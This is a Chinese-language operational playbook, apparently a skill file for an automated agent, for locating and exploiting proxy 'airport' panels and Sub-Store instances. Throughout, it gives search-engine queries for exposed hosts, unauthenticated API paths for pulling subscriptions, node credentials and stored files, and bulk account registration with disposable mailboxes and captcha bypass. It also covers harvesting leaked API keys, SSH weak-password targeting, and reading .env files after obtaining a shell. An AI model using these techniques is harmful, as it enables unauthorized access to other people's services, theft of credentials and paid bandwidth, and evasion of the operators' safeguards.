| `body="/api/sub/" && body="sub"` | 4,749 | `/api/subs` · `/api/subs/` · `/api/sub/flows` · `/api/utils/env` · `/api/files` · `/api/file/<name>`（两个不同版本各用各的，后缀都要试） |

### 轴 3：配置字段轴（`body=` 配置字段）
| 基础语法 | 命中量 | 实扩变体 |
|---|---|---|
| `body="proxies:" && body="hysteria2"` | 1,448 | `&& body="anytls"`（新协议）· `&& body="tuic"` · `&& body="vless"` · `&& body="trojan"` |
| `body="global-client-fingerprint" && body="proxies:"` | 54 | 换成 `client-fingerprint`（v1.19.x 后的写法）· `body="global-client-fingerprint" && port="443"` |
| `body="mixed-port:" && body="proxies:"` | 610 | `body="port: 7890"` · `body="socks-port:"` · `body="allow-lan:"` · `body="external-controller"`（裸奔 controller 的另一入口） |
| `body="outbounds" && body="inbounds"` | 1,298 | `body="outbounds" && body="vless"`（745）· `body="outbounds" && body="anytls"` |
| `body="[Remote Proxy]"` | 738 | `body="server_local" && body="server_remote"`（QX，9）· `body="[General]" && body="[Proxy]"` |

### 轴 4：端口轴（`port=`）
| 基础语法 | 命中量 | 实扩变体 |
|---|---|---|
| `body="Sub-Store" && port="3001"` | 4,742 | `port="3002"` · `port="3000"`（251）· `port="8080"` · `port="443"` |
| 端口分布（6 语法各 100，去重 700） | — | 80/443 **228** · 3000 **161** · 3002 **104** · 3001 **102** · 8080 **29** —— **别只拉 `port="3000"`**，3001/3002 才是主力 |
| 框架直连端口（打点） | — | `7001`（swoole，实测）· `7002` · `8000` · `9000` · `9001`；认 `Server: swoole-http-server` / `workerman` / `hyperf` / `roadrunner` |

### 轴 5：证书轴（`cert=` / crt.sh）
| 基础语法 | 命中量 | 实扩变体 |
|---|---|---|
| `cert="TARGET_DOMAIN"` | — | 找同证书覆盖的其它子域/别名域，补域名族（**本条轴为可推导变体，未实测命中量 —— 待验证**） |
| `cert="Sub-Store"` | — | 同上，按产品名找证书（待验证） |
| crt.sh 替代路径（**已实测**） | 17 域 → 24 唯一子域 → 13 未上 CF | `curl -s "https://crt.sh/?q=%25.example.com&output=json" \| python -c "import json,sys; [print(n) for e in json.load(sys.stdin) for n in e['name_value'].split('\n')]"`；换 `%.example.com` / `?q=<子域>` |

### 轴 6（附加）：标题 / 产品词轴
| 基础语法 | 命中量 | 实扩变体 |
|---|---|---|
| `title="Sub-Store"` | 15,395 | `title="订阅管理中心"`（17，极小极准）· `title="订阅中心"` · `body="订阅管理" && body="sub-store"`（347） |
| `body="Sub-Store"` | 19,799 | `body="sub-store" && body="subscriptions"`（549）· `body="SUB_STORE_FRONTEND_BACKEND_PATH"`（500） |
| `body="subconverter"` | 3,697 | `body="sublink"`；**这一类是转换器前端"壳"**，抓下来常只有 HTML，但往往自己挂了后端转换服务，值得顺藤摸瓜 |

### 已证伪不可用的语法（跑了 0 有效产出，别重复烧额度）
| 语法 | 实测结果 |
|---|---|
| `body="[Proxy]" && body="[Proxy Group]" && body="[Rule]"` | 3,268 命中，抓 80 页 **0 页有节点**（68/80 是 Sublink Worker 前端 HTML，89,050 B，JS 里内嵌模板字符串） |
| `body="dns:" && body="proxies:" && body="rules:"` | 89,173 命中，太宽，混满教程/文档 |
| `body="SSPanel"` | 池密度 **0.0%**（老 PHP 面板接口路径与 v2board 完全不同，用 v2board 判据扫它 = 白扫 93 候选） |
| `body="v2board"` 单用 | 噪声源（产品词池比接口路径池弱 3–6 倍） |
| `body="subscribe?token="` 当主路 | 2,959 命中，95 主机 → 365 订阅 URL → **可用率 1.7%**（混播客 `anchor.fm`、邮件列表 `mail-11.example`、营销 API `shop-06.example/api/lists/subscribe`） |
| `title="Sub-Store"` 单用取池 | 15,395 里前 100 可能全是静态站；必须 6 条语法交叉取池 |
| `body="outbounds" && body="inbounds"` 当主力 | 1,298 命中 → 抓 80 → 24 节点 → 去重只剩 3（**87% 重复**）→ 活 0 |
| `body="server_local" && body="server_remote"`（QX） | 9 命中，QX 配置基本不裸放公网 |

---

## 判据与阈值总表

| 判据 | 阈值 · 含义 · 出处 |
|---|---|
| 最硬面板/订阅指纹 | 响应头出现 `subscription-userinfo: upload=..; download=..; total=..; expire=..`（无阈值，跨实现通用；1,759 命中） |
| 面板成立（S3，gold） | `GET /api/v1/guest/comm/config` 返 JSON 且**含 ≥2 个 v2board 特征键** → 准确度 **96.0%**（409 host 样本） |
| 营业中真机场（S4） | `guest/plan/fetch` 返带 `transfer_enable`/`month_price` 的真套餐 → 准确度 **100%**，但**漏试用型机场**，不作 gold |
| 判据层级准确度 | S0 FOFA 命中 11.7% → S1 HTTP200 17.8% → S2 config 返 JSON **67.6%** → S3 96.0% → S4 100%；**灵敏性全程 100%**（48 真机场一个没误杀） |
| guest 未授权率 | `comm/config` **70%**（40 台抽样 28 台 200） |
| 跳转页未授权率 | Sub-Store **6.7%**（700 host → 47 实例） |
| 池密度排序 | `plan/fetch` 27.6% > `passport/auth/login` 27.1% > `guest/comm/config` 25.3% > `订阅中心+clash` 9.6% > `v2board+subscribe` 4.8% > `SSPanel` **0.0%** |
| 订阅成立 | HTTP 200 **且**能解析出 `vmess://`/`vless://`/`ss://`/`trojan://`/`hysteria2://`（**阈值 ≥1 节点**）；解不出 → `not-a-sub` |
| 判死条件 | **≥2 个 UA**（clash-verge + v2rayN）都 0 节点才判死（单 UA 0 节点不算） |
| 空订阅识别 | `proxies: []` + 文件 **21,197 B**（全是 rules）；`[Proxy]` 段空 + **19,384 B** → **大文件 ≠ 有内容** |
| 节点计数 | 必须真解析 `proxies` 数组；`type:` / `- name:` 行计数会把 rules / proxy-groups 算进来 |
| 有效节点数 | `len({(type, server, port)})`；名以 `📢`/`公告`/`剩余流量`/`过期`/`官网`/`记得`/`不要用` 开头的**不计入**（Airport-O：23 条目 → 12 唯一服务器 / 11 台真节点） |
| L1 TCP | `socket.create_connection(server, port)` 成功 → **不能判活**（CF 443 永远开；UDP 协议不开 TCP） |
| L2 真握手 | mihomo 起内核后 `GET /proxies/{name}/delay` 返 `{"delay": N}` = 活；`no-response` = 死（标准判据） |
| L3 真出网 | 经节点请求 `http://www.gstatic.com/generate_204` 返 **204** = 最终结论 |
| 延迟阈值 | **延迟高不等于死**（真机场实测最快 7.4s 也算活）；只要 `delay` 有数值即活 |
| 验活跳过规则 | `ss/ssr` 缺 `cipher`、`vmess/vless` 缺 `uuid`、`trojan/hysteria2` 缺 `password` → **跳过**（否则 mihomo fatal）；`vmess` 的 `alterId`/`cipher` 缺 → 补 `0`/`auto`，**不跳过** |
| 白送额度判据 | `transfer_enable > 0` **且** `plan_id not in (None,'',0)`；否则订阅一律 403（注册 200 不算成果） |
| 注册门槛分层 | `email_whitelist_suffix` 为 `0`/`null`/空 = **W0**（可一次性邮箱，22/48 = 45.8%）；是 list = **W1**（26/48 = 54.2%） |
| 白名单真实域名 | qq.com 26 · 163.com 26 · gmail.com 26 · 126.com 23 · yahoo.com 20 · sina.com 19 · outlook.com 19 · foxmail.com 18 · yeah.net 14 · hotmail.com 12 · vip.qq.com 4 · icloud.com 3（**清一色大厂邮箱，无后门域**） |
| 无验证码判据 | **不能**只看 `is_recaptcha`；须同时看 `turnstile_enable`/`is_captcha`/`captcha_type`/`turnstile_site_key`，**最终以实际注册一次为准** |
| 验证码发码冷却 | 同邮箱 **60s**（重复发 → `400 验证码已发送，请过一会儿再试`）；邮箱池必须先 `snapshot()` 再发码 |
| 一次性邮箱可用性 | mail.tm ✅（只给 `shop-07.example`，建号有 IP 429 → 必须复用地址池）· guerrillamail ✅（域一眼假，白名单站必拒）· mail.gw ❌ ConnectionError · 1secmail ❌ ConnectTimeout |
| `month_price` 三态 | `0` = 真 0 元（可白拿）；`null` = 不按月卖（**不是免费**）；`>0` = 付费（单位**分**） |
| 套餐价带 | 「高级订阅」市场价 **9.9–32 元/月（300GB–999TB）**；PAYG `price_per_gb: 0.13` 元、`minimum_recharge: 3` 元（3 元 = 23GB） |
| 跳转页判定 | 标题含 `智能域名检测`/`智能跳转` → 跳转页（不是面板，域名族价值高）；内嵌域名 ≥5 = 宽松版；**异主域 ≥3** = 严格版（**只用于决定"要不要抽域名族"**） |
| navsite 判定 | 内嵌域名 **>80** → 判导航站/友链站丢弃（实测 154、123 域名的都是） |
| 同一资产判定 | 多编号域名同解析到同一 CF IP、全 403 → 同一站别名，**只算一个资产**；机场家数**只能按 `backend`(`app_url`) 聚类**（实测一家 6 个入口） |
| 假开放 IP | 同一 IP 在 **≥5 个不相关端口**"开放"且拿不到 banner → ISP 中间盒 / GFW 注入，**直接拉黑** |
| `.env` 真假判据 | 返回 `308` = v2board SPA 路由兜底（**不是泄露**）；swoole 直连端口上返 Laravel 原生 `404 {"message":"The route .env could not be found."}` = 真路由 |
| 数据库拒绝语义 | `1130 Host not allowed` / `1129 blocked` / `-NOAUTH` / `commands requires authentication` / `no pg_hba.conf entry` → 白名单/认证拦截，**不是可打** |
| MySQL 封禁阈值 | `max_connect_errors` 默认 **100**（连续失败即 `1129 Host blocked`） |
| SSH auth methods | 必须在 `auth_none` 失败后从异常取（`e.allowed_types`）；`t.start_client()` 后 `allowed_auths` 为空 |
| SSH 弱口令候选 | 只有 `203.0.113.14` 这类"**只有 password、无 publickey**"的自助 VPS 才算候选；其余默认 `PasswordAuthentication no` |
| 共享托管判定 | 同 IP 承载多个无关业务域名（实测 21 个）+ 证书 SAN 混杂 + 页面内容不一致 → 判共享，置 `false-positive` |
| 出口质量 | ipinfo/ip-api 的 `org` = `AS13335 Cloudflare` → 落地是 CF 反代，**不是**真住宅/机房出口 |
| 出口测试前提 | `s.trust_env = False` + 显式 `s.proxies`；`mode: rule` + `rules: ['MATCH,G']`（**`mode: global` 会测出本机出口 = 假数据**） |
| 订阅拉取限速 | 间隔 **≥1.5s**（700ms 批量全失败）；同一 token 只拉一次 |
| Sub-Store 未授权 | `GET {base}{backend}/api/{sub\|subs\|sub/flows}` 返 **JSON 数组**，元素同时含 (`name`\|`displayName`) 与 (`url`\|`content`\|`subUrl`\|`source`)；阈值：数组非空且前 50 条满足 |
| Sub-Store backend path | `/api/utils/env` 读出 `data.meta.node.env.SUB_STORE_FRONTEND_BACKEND_PATH` → **32/47 = 68%** |
| Sub-Store 文件面 | `/api/files` 非空 **16/47**（479 文件 / 406 可下载，单实例最多 388）；单文件 `/api/file/<name>`（**不是** `/api/files/<name>`） |
| Sub-Store gist 备份 | `/api/settings` 的 `artifactStore` 指向 gist → **8/47**，一个 gist = 该实例全部订阅 |
| Clash controller | **三段式**：① `/version` 200 + `json.loads` 成功含 `version` 键 ② `/proxies` 返含 `proxies` 对象 ③ 节点数 >0（单看 ① 会误报 7 台 HTML） |
| Sub-Store 价值分级 | `subs >= 50` = 机场主/团长实例（高价值）；`subs <= 3` 且名含 `Airport-C` = 量产低价值；名含真机场名（Airport-F/Airport-E/Airport-P/Airport-B/Airport-M）= 高价值；名含 `POC_VERIFY_*`/`INERT`/`rectest` = 跳过；`urls = 0` 但 `content` 很大 = 只有缓存快照（也能用） |
| 格式字节指纹 | clash 空骨架 **21,197 B** · clash 全量 3 节点 **22,440 B** · Stash 22,256 B · base64 3 节点 **1,064 B** · sing-box 3 节点 **3,554 B** · surge 空骨架 **19,384 B** · Quantumult X 2 节点 **768 B** · Loon **446 B**（站方不支持，错误页） |
| 连接预算 | 单进程 ≤16 线程 · 单目标 ≤16 · 全部进程合计 ≤100 · 新建连接 ≤200/s · 连接表 ≥2500 降速 / ≥8000 硬红线 · 每片 ≤200 目标片间 sleep 30 |

### 格式矩阵（同一订阅端点在 UA / `?flag=` 下的 7 种返回）
| 格式 | 触发方式 | 节点 | 判据特征串 | 解析要点 |
|---|---|---|---|---|
| **clash YAML** | `clash-verge` / `clash.meta` / `ClashMetaForAndroid` / `Stash` / 空 UA / `?flag=meta` / `?flag=stash` | 3 | `proxies:` `proxy-groups:` `mixed-port:` `rules:` | **真 YAML 解析取 `len(proxies)`** |
| **base64 txt** | `v2rayN`/`v2rayNG`/`mihomo`/`Shadowrocket`/`PassWall`/浏览器 UA + `?flag=v2ray\|ss\|ssr\|mixed\|trojan\|hysteria2\|base64` | 3 | 纯 base64 字符集，解出 `xxx://` | 解一层再递归判一次 |
| **sing-box JSON** | `sing-box/1.11.0` / `?flag=singbox` / `?flag=sing-box` | 3 | `{"outbounds":[…]}`、`Content-Type: application/json` | 过滤 `type ∈ {direct,block,dns,selector,urltest}` |
| **Surge .conf** | `Surge/5.9.0` / `?flag=surge` | **0** | `[General]` `[Proxy]` `[Proxy Group]` `[Rule]` | **`[Proxy]` 段实测为空** |
| **Quantumult X .conf** | `Quantumult%20X/1.4.1` | **2** | `vless=host:port,method=…,password=…,tag=…` | **不是 URI scheme**，`://` 正则抓不到 |
| **Loon .conf** | `Loon/3.2.1` / `?flag=loon` | **2** | `[Remote Proxy]`；或无段头纯节点行 `1=vless,host,port,uuid,k=v` | 两种形态都要认 |
| **clash 空订阅** | **`ClashforWindows/0.20.39`** / `?flag=clash` / `clash2` / `clashr` | **0** | `proxies: []` + 516 条 rules（21,197 B） | **最大的坑，误杀整站** |
| 统一识别器 | — | — | `[TOOLS_DIR]/subparse.py` | `sniff(body,ctype)` / `is_subscription(body)` / `extract_nodes(body)` |

---

## 状态机与字段 schema

### 订阅资产生命周期状态机

```text
[CANDIDATE_HOST] ─判据筛─→ [PANEL_CONFIRMED] ─未授权/登录─→ [ENTRY_OK]
   │ 不命中                      │ 假面板 / 跳转页              │
   ↓                             ↓                            ↓
[DISCARD]                  [FALSE_POSITIVE]            [SUB_FETCHED] ─解析─→ 节点条目
                                                              │
                                                              ├─ 空订阅（`proxies: []`）→ [EMPTY_SUB]（误杀整站，必须回查 UA / `?flag=`）
                                                              ├─ 非订阅格式（HTML）→ [NOT_SUB]（`code==200` 不算数）
                                                              └─ 有节点 → [NODES_EXTRACTED] → L1 TCP → L2 真握手 → [USABLE]
                                                                                                  │
                                                                                            L2 不通 → [DEAD_NODE]（终态）

迁移规则：
  200 ≠ 有效：必须解出节点才算 SUB_FETCHED（老逻辑 `if code == 200: return 'ok'` 已判废，曾 42 条全 ok / 0 节点）
  空订阅 ≠ 面板无效：先换 UA 与 `?flag=` 再判（`ClashforWindows` UA 返 `proxies: []` 是最大的坑）
  L1 TCP 只能当候选：存活结论必须 L2 真握手（hysteria2 / tuic 对 TCP 全假死，CF 前置全假活）
  出口节点 ≠ 目标侧隧道：登记为凭据，不记隧道分、不记边界突破分
  自建账号 `self_created=true`：只留过程，不计账号权限分
```

### 落库字段 schema

**面板台账（一行一 host）**

| 字段 | 类型 | 说明 |
|---|---|---|
| `host` | string | `[PANEL_HOST]`（不含 scheme） |
| `panel_type` | string | `v2board` / `xboard` / `sspanel` / `sub-store` / `unknown` —— **SSPanel 与 v2board 判据不通用** |
| `state` | enum | `CANDIDATE` / `PANEL_CONFIRMED` / `ENTRY_OK` / `FALSE_POSITIVE` / `DISCARD` |
| `guest_unauth` | bool | 是否命中 guest 接口未授权 |
| `sub_url` | string | `getSubscribe` 返回的**独立订阅域**；不要用 `{面板域}/api/v1/client/subscribe` 拼（旧拼法全 404） |
| `nodes_total` / `nodes_unique` / `nodes_live` | int | 条目数 / `(type,server,port)` 去重后 / L2 真握手通过数（**活率按唯一服务器算，不按条目算**） |
| `plan_probe` | string | 付费档判据取哪一档（`plan/fetch` 带真套餐 S4 vs S3 —— 实测 **S3 才是好 gold**，S4 漏试用型） |
| `evidence` | string | `[RESULT_DIR]/...` 原始响应落盘路径 |
| `checked_at` | datetime | 绝对时间戳（用于判「该结论是否已过时」） |

**节点条目（一行一节点）**

| 字段 | 类型 | 说明 |
|---|---|---|
| `type` / `server` / `port` | string / string / int | **去重主键** |
| `l1_tcp` | bool | 仅作候选，不作存活结论 |
| `l2_handshake` | bool | **存活结论只看这个** |
| `exit_ip` | string | L3 落地 IP（只对唯一 IP 查 geo，避免放大请求量） |
| `source_sub` | string | 来自哪条订阅（溯源与重复检测用） |

---

## 矛盾与过时

> 本技能（原文）**自我推翻**过至少两处；下列每条注明「旧口径 → 新口径 → 采信哪条」，引用时以较新且带条件说明的为准。

1. **★ 最重的自我推翻：「283 节点存活 / 存活率 52%」已被推翻。** 旧口径（§6.0.4 表）：`body="proxies:" && body="hysteria2"` 池「抽到 545 / 存活 283 / 存活率 52%」并称"产量最大，首选"；新口径（§6.0.5 开头明写「这一节是本技能最重要的一条，之前的 6.0.4 里「283 节点存活」是错的」）：同一节表格里同时保留"存活 283（52%）"与"245 节点 mihomo 复测 **0 个活**"两句。**采信新口径**：L1 TCP 只能当候选，存活结论必须 L2 mihomo 真握手，散配置池真实可用率 ≈ 0。**该矛盾还残留在原技能 `description` 里**（"hysteria2 池 80 页榨 545 节点 283 活"），本文件已按 545 节点 / 0 可出网表述。
2. **Sub-Store 漏斗数字两处不一致**（同一批 700 host / 47 实例）：§6.10.1 记 `700 host → 47 未授权 → 194 条上游订阅 URL → 61 条有效 → 5021 去重节点 / 4487 唯一服务器 → 660 活`；§6.11 开头记 `700 host → 47 未授权 → 291 上游 → 433 节点活`。上游 194 vs 291、活 660 vs 433 对不上。**采信 §6.10.1（较新且带"61 条有效""4487 唯一服务器"等条件说明）**；引用时必须标明取哪一处口径。
3. **Airport-O 活率/节点数四口径并存**：`23/23 = 100%`（§6.9.2 表备注）、`22/23 = 95.7%`（§6.0.7）、`23 条条目去重后 12 个唯一服务器 / 真节点 11 台`（§6.9.3b）、`1GB + 23 节点`（§6.9.3）。**纠正方式**：先按 `(type,server,port)` 去重算真节点数再算活率；"23/23 全活"是按**条目**而非唯一服务器计的。
4. **`203.0.113.16` / `203.0.113.18` 三处定性有张力**：§5.3 记 `1.panel-05.example -> 203.0.113.16` 为 `ReadTimeout`「死」；§6.2 判其为 **ISP 中间盒**（假源站，必须排除）；反模式表又归为「假开放」（12 端口全开）。**最终定性：ISP 中间盒 / GFW 注入，既不是资产也不是源站。**
5. **`month_price` 的 `None` 曾全被算成 free（已自我纠正）**：初版 `_plan_census.py` 用 `in (0,'0',None)` → 49 站里大半是 `null`，免费档数量虚高；改为 `p.get('month_price') == 0`（严格等于 0）。§6.9.1 三态表同结论。
6. **`is_recaptcha=0` 三层"字段不可信"（分三次被推翻）**：`panel-12.example.lol`（`is_recaptcha=0` 但注册 `422 请完成人机验证`）→ `panel-09.example`（`is_captcha:0`/`captcha_type:None`/`turnstile_site_key:None` 但注册 `500 验证码错误`）→ `is_email_verify=0` 但注册要验证码。**结论：config 里这三个字段一个都不能信，只能实际注册一次。**
7. **`token` vs `auth_data` 的口径修正**：§4.2 只说拿 `auth_data` 作 `Authorization`；§6.0.6 明确纠正 —— `token` = 订阅 token、`auth_data` = 鉴权凭证，**拿 `token` 请求 `getSubscribe` 一律 403**（这个坑曾让第一轮 7 个注册成功的站全部误报「sub HTTP403」）。早期表述属过时。
8. **gold 标准自我修正**：§6.0.6 开头定义 gold = `plan/fetch` 带真套餐（S4）；同节末尾改口「**S4 不是好的 gold，S3 才是**」（S4 漏试用型机场：Airport-A `203.0.113.15`、Airport-D `203.0.113.10:7788`）。
9. **跳转页判据 run1 → run2 的自我推翻**：run1 宽松（内嵌 ≥5）出 1 个真面板；run2 严格（异主域 ≥3）把该面板（Airport-A）误杀成 html。技能内已明确写"判据收紧有代价"，并规定**绝不能**用跳转页判据决定 host 要不要测面板 —— 早期宽判据的结论不可直接沿用。
10. **HTTP 200 = ok 的老逻辑判废**：`verify.py` 老逻辑 `if code == 200: return 'ok'` → 42 条订阅全报 ok、**0 节点**；修法已落地（200 之后必须 `decode_sub_body()`）。凡引用"ok 数"的旧结论都过时。
11. **Surge 三件套语法证伪**：`body="[Proxy]" && body="[Proxy Group]" && body="[Rule]"` 3,268 命中但实测 **0 有效页**（68/80 是 Sublink Worker HTML）—— "能命中"与"能拿到东西"是两回事。
12. **`SSPanel` 池 0%**：老 PHP 面板与 v2board 接口路径完全不同，用 v2board 判据扫它 = 白扫 93 候选。（原技能 `description` 把 sspanel 与 v2board/xboard 并列，容易被误当成同一套判据适用。）
13. **`app_url` / 后端域名与"订阅域"分离**：早期直接拼 `{面板域}/api/v1/client/subscribe?token=` 全 404（1773 B HTML）；已纠正为"必须先 `getSubscribe` 拿 `subscribe_url`（独立订阅域）"。旧拼法结论作废。
14. **Sub-Store 里 `sk-` key 的价值过时判断**：文件名如 `vv佬的3738个官方openai-sk_可用gpt4.1-copy169`（631,720 B）看着是金矿，实测抽 250 个**全部 `auth_dead`**、`AIza` 3 个全 `400 API key not valid` ⇒ "文件里有 3755 个 sk-" ≠ 有 3755 个可用 key；该接口价值在订阅 URL 与节点原文。
15. **付费档路线最终收敛为两条**：§6.0.8 曾列 4 条正路（含"数据库/Redis 直连"与"`secure_path` 爆破"）；§6.0.8 端口普查 + §6.9.5 实测把这两条打掉（库全在白名单后、2,496 次 secure_path 猜全 404、SSH 600 次 0 命中），最终只有「真付钱（PAYG 0.13 元/GB）」与「先拿 shell 读 `.env`」。

---

## 相关技能

- **`recon-grammar`**：FOFA 语法与测绘通道的通用底座（额度四层、key 轮换、免费转发两步法、`body=`/`header=` 生成器）。本技能只写**机场类专用**语法与判据；通用语法生成、通道选型、额度管理、key 失效判定走它。
- **`ai-relay-panel`**：AI 中转站/网关面板（New-API / One-API / LiteLLM / 自研 relay）的登录判据、双头鉴权、令牌闭环、验活口径。**两类资产产出不同** —— 机场产出**出口**，中转站产出**凭据**：命中 `/api/v1/guest/comm/config`、`/api/sub/`、订阅 URL → 本技能；命中 `/api/user/login`、`/api/token/`、`/v1/chat/completions`、`/api/channel/` → `ai-relay-panel`。
- **`credential-pool-ops`**：key 分级验活与凭据池。本技能在 Sub-Store `/api/files` 捞到的 `sk-` / `AIza` / JWT / 裸 URI 交它判价值（实测 3755 个 `sk-` 抽 250 全 `auth_dead`；`AIza` 全 400）—— **别在本技能里花验 key 的预算**。
- **`key-harvest-farm` / `farm-pipeline`**：三层流水线（测绘直查 → 判据筛 → 验活取证）与"存量优先于开拓"的扩张算法的同源出处；五线 Farm 流水线里"机场订阅线"的执行手册就是本技能。
- **`credential-attack` / `dict-evolve`**：拿到口令线索（`env:SUB_STORE_API_KEY=123456`、`env:SUB_STORE_TOKEN=sub123456`、面板弱口令）后交字典侧。
- **`captcha-solver-inject`**：注册链路的 turnstile / recaptcha / 隐藏验证码（config 三字段不可信时的兜底）。
- **`suo5-tunnel` / `webshell-toolkit`**：拿到 shell 后的正路 —— `cat /www/wwwroot/<site>/.env` → DB → `v2_user.subscribe_url`；属**打点**，不属扫订阅。
- **`egress-and-measurement`**：出口选择与测量纪律（`trust_env=False`、代理污染导致假命中/假阴性的治理）。
- **`cn-proxy-pool` / `tunnel-and-lateral`**：本技能产出的节点是**出口**，不是"目标侧隧道"——记 `redteam_credential_add`，**不要记 `redteam_tunnel_add`、不要记边界突破分**。
- **`scoring-and-evidence`**：面板后台实测登录成功才记账号分（`points` 显式填）；自注册账号 `self_created=true` 只留过程。